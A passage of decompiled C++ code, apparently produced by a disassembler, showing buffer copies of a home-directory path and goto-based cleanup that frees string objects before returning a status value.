                memmove(v118, v119, v97);
                goto LABEL_86;
              }
            }
            if ( v96 >= 0 )
              v111 = (void **)&__dst;
            else
              v111 = __dst;
            memmove(v110, v111, v97);
            goto LABEL_66;
          }
        }
        if ( v96 >= 0 )
          v103 = (void **)&__dst;
        else
          v103 = __dst;
        memmove(v102, v103, v97);
        goto LABEL_46;
      }
    }
    memmove(p_dst, pw_dir, v93);
    goto LABEL_28;
  }
  v28 = 0;
  if ( v350 < 0 )
    goto LABEL_10;
LABEL_516:
  if ( v352 < 0 )
  {
LABEL_11:
    operator delete(v351[0]);
    if ( SHIBYTE(v354) < 0 )
      goto LABEL_12;
    goto LABEL_518;
  }
LABEL_517:
  if ( SHIBYTE(v354) < 0 )
  {
LABEL_12:
    operator delete(v353);
    if ( v356 < 0 )
      goto LABEL_13;
LABEL_519:
    if ( (SHIBYTE(v358) & 0x80000000) == 0 )
      return v28;
    goto LABEL_14;
  }
LABEL_518:
  if ( (v356 & 0x80000000) == 0 )
    goto LABEL_519;
LABEL_13:
  operator delete(v355[0]);
  if ( SHIBYTE(v358) < 0 )
LABEL_14:
    operator delete(v357);
  return v28;
}
